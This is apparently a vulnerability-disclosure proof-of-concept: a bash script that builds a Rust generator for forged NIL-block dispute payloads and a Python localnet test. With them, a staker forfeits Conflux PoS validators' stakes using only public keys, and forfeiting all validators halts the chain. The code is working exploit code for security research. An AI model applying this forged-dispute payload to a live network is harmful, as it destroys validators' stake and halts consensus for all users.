#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation harness. Version: RACE4.
#
# Design (all evidence-based, see notes in the Python test):
#   * voting is NEVER stopped: stop_voting() lives in safety-rules; setting
#     is_voting=false freezes the pacemaker (no candidate, round stuck).
#   * exactly ONE proposal per (node, round), parent = block at round-1.
#     Re-proposing the same round with a different parent/timestamp would
#     create REAL equivocation and contaminate the experiment.
#   * clean attribution: all four accounts are snapshotted; only the victim
#     may change. Committee claim is "victim excluded", not "power dropped".
#   * PoS terms advance by PoS ROUNDS, not PoW block count -> poll epoch.
#   * optional PHASE 2 disputes the remaining validators and observes halt
#     with INVERTED logic (epoch STOPS advancing / committee empty).
#
# Env:
#   POC_PHASE2=0  -> skip the halt phase (phase 1 alone is a complete PoC)
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"
export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " localnet confirmation harness RACE4"
echo "=================================================================="

echo "[1/6] Checking toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    cargo: $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"
ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Setting up Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    venv python: $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

echo "[4/6] Creating Rust helper (JSON address + payload)..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"

cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Emit forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks at the same epoch/round with DIFFERENT round-0 QC payloads.
//! Round-0 QCs need no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 {
        eprintln!("Usage: {} <bls_hex> <vrf_hex> <epoch> <round>", a[0]);
        std::process::exit(1);
    }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls key");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf key");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr,
        bls_pub_key: bls,
        vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(),
            bcs::to_bytes(&nb).unwrap(),
        )),
    });

    let mut addr_hex = String::from("0x");
    for b in addr.as_ref() { addr_hex.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": addr_hex, "payload": payload }));
}
RUST_EOF

( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )
echo "    Helper built"

echo "[5/6] Creating Python PoC test (RACE4)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

Any registered staker can forfeit a validator's stake using two FABRICATED NIL
blocks (round-0 QCs, no signatures). No victim key material, no real equivocation
by the victim.

SCOPE
  The authorization decisions (mempool admission: validate_dispute_simple +
  verify_signature; proposal packing: verify_dispute + validate_dispute;
  execution: forfeit_node) are proven by the in-process Rust PoC, which also
  carries the CIP-173 negative control. THIS run proves the same payload lands
  and commits in a real 4-node network. Delivery here uses the test-only hook
  test_posForcePropose, which substitutes the SUBMISSION CHANNEL only.

WHY VOTING IS NEVER STOPPED
  stop_voting() lives in safety-rules and sets is_voting=false. Observed effect
  in node0/pos.log: choose_proposal_to_vote None, SyncInfo[HQC:1 HCC:0 HTC:None],
  round frozen, committed_round 0 — the pacemaker dies and nothing can commit.

WHY ONE PROPOSAL PER (node, round)
  Forcing two different blocks from the same author at the same round is REAL
  equivocation. That would contaminate the "no real equivocation" claim and
  perturb the committee. So each (node, round) is attempted at most once, with
  exactly one parent: the block at round-1.
"""
import os, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE4 (clean attribution, deduped proposals)"
PHASE2 = os.environ.get("POC_PHASE2", "1") == "1"


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()      # 4 nodes, default config => CIP-173 inert

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: authorization gates proven by the in-process PoC (with CIP-173")
    print("       negative control). This run proves live-network landing/commit.")
    print("       Delivery uses test_posForcePropose (submission channel only).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)

    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    def acct(a):
        return client.pos_get_account(a)["status"]

    def avail(a):
        return int(acct(a)["availableVotes"], 0)

    def snapshot():
        return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n  {tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot()
    show("accounts:", before)
    cb = committee()
    power_before = int(cb["totalVotingPower"], 0)
    print(f"\n  committee members={len(cb['nodes'])} total_power={power_before}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    # ---- deduped injection: at most ONE proposal per (node, round) ----
    tried = set()

    def sweep(target, max_attempts=45):
        ok = err = 0
        samples = []
        for attempt in range(max_attempts):
            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            ch = chosen(node0)
            if isinstance(ch, dict) and "hash" in ch and "round" in ch:
                by_round.setdefault(int(ch["round"], 16), ch["hash"])
            if not by_round:
                print(f"  FATAL: no parent blocks; raw={blocks}")
                pytest.fail("cannot derive any parent block")
            h = max(by_round)
            if attempt == 0:
                print(f"  block tree rounds={sorted(by_round)} target rounds=({h+1},{h},{h+2})", flush=True)
            for r in (h + 1, h, h + 2):
                parent = by_round.get(r - 1)      # exactly one parent per round
                if parent is None:
                    continue
                for n in nodes:
                    key = (n.index, r)
                    if key in tried:
                        continue                  # never re-propose a round
                    tried.add(key)
                    try:
                        n.test_posForcePropose(hex(r), parent, [target["payload"]])
                        ok += 1
                    except Exception as e:
                        err += 1
                        if len(samples) < 5:
                            samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")
            client.generate_empty_blocks(3)
            if avail(target["addr"]) == 0:
                return True, ok, err, samples, attempt + 1
            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"available={avail(target['addr'])}", flush=True)
            time.sleep(0.3)
        return False, ok, err, samples, max_attempts

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, ok, err, samples, att = sweep(v0)
    print(f"\n  force_propose OK={ok} ERR={err}   attempts={att}")
    for s in samples:
        print(f"  ERR: {s}")
    assert landed, "dispute never committed — read OK/ERR above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot()
    show("accounts:", after1)
    print("\n  NOTE: forfeited() is still 0 here. It only grows at withdrawal")
    print("        maturity; the forfeit itself is visible as availableVotes=0")
    print("        plus exempt_from_forfeit being set (see in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0, "victim must be forfeited"
    for v in victims[1:]:
        assert int(after1[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on node{v['i']} — attribution not clean"
    print("\n  attribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch now={ep0}; PoS terms advance by PoS ROUNDS, not PoW blocks.")
    print("  polling until the epoch actually advances...", flush=True)
    advanced = False
    deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20)
        time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True
            break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced {ep0} -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee()
    assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\n  victim present in committee: {present}")
    print("  (total_power is reported for context only; committee size can vary")
    print("   between terms for reasons unrelated to this dispute, so it is NOT")
    print("   used as the attribution assertion.)", flush=True)
    assert not present, "victim was re-elected despite forfeit"
    print("\n  IMPACT 1 CONFIRMED: forged dispute -> availableVotes=0 -> victim")
    print("  excluded from the next-term committee.", flush=True)

    if not PHASE2:
        banner("RESULT")
        print("  Phase 1 complete. Set POC_PHASE2=1 to also observe full halt.\n", flush=True)
        return

    banner("PHASE 2 — dispute the remaining validators, then observe HALT")
    for v in victims[1:]:
        print(f"\n  target node{v['i']} {v['addr'][:18]}..", flush=True)
        ok2, err2, s2, att2 = None, None, None, None
        landed2, ok2, err2, s2, att2 = sweep(v)
        print(f"    OK={ok2} ERR={err2} attempts={att2} landed={landed2}", flush=True)
        for s in s2:
            print(f"    ERR: {s}")
        assert landed2, f"dispute against node{v['i']} never committed"
    after2 = snapshot()
    show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims), "all validators must be forfeited"

    banner("IMPACT 2 — terminal state (inverted observation)")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={epA}. Waiting for the boundary that elects the new committee...", flush=True)
    moved = False
    deadline = time.time() + 180
    while time.time() < deadline:
        client.generate_empty_blocks(10)
        time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True
            break
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  epoch {epA} -> {epB} (boundary reached: {moved})", flush=True)
    ca2 = committee()
    n2 = len(ca2["nodes"]) if ca2 else -1
    p2 = int(ca2["totalVotingPower"], 0) if ca2 else -1
    print(f"  committee members={n2} total_power={p2}")
    if ca2:
        for nd in ca2["nodes"]:
            print(f"    {json.dumps(nd)}")

    print("\n  halt watch: with no committee there is no proposer and no quorum,")
    print("  so the epoch must STOP advancing. Watching for 45s...", flush=True)
    t_end = time.time() + 45
    while time.time() < t_end:
        client.generate_empty_blocks(10)
        time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    halted = (epC == epB)
    print(f"  epoch after watch = {epC}  -> halted={halted}", flush=True)

    assert (n2 == 0 or p2 == 0 or halted), \
        f"expected empty committee or observed halt (members={n2} power={p2} halted={halted})"

    banner("RESULT")
    print("  Phase 1: forged dispute forfeited ONE validator; only that validator")
    print("           changed; it was excluded from the next-term committee.")
    print("  Phase 2: all validators forfeited; terminal state observed above")
    print("           (empty committee / epoch stopped advancing).")
    print("  Boundary: the PoS-side unlock signal is suppressed. Effects on funds")
    print("           held by the PoW staking contract are out of scope here.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created (self-check passed)"

echo "[6/6] Running PoC on 4-node localnet (PHASE2=${POC_PHASE2:-1})..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""
echo "exit=$RC   log: $OUT/localnet.txt"
echo "PoS trace logs survive in the tmpdir printed above (node*/pos.log)."
exit "$RC"
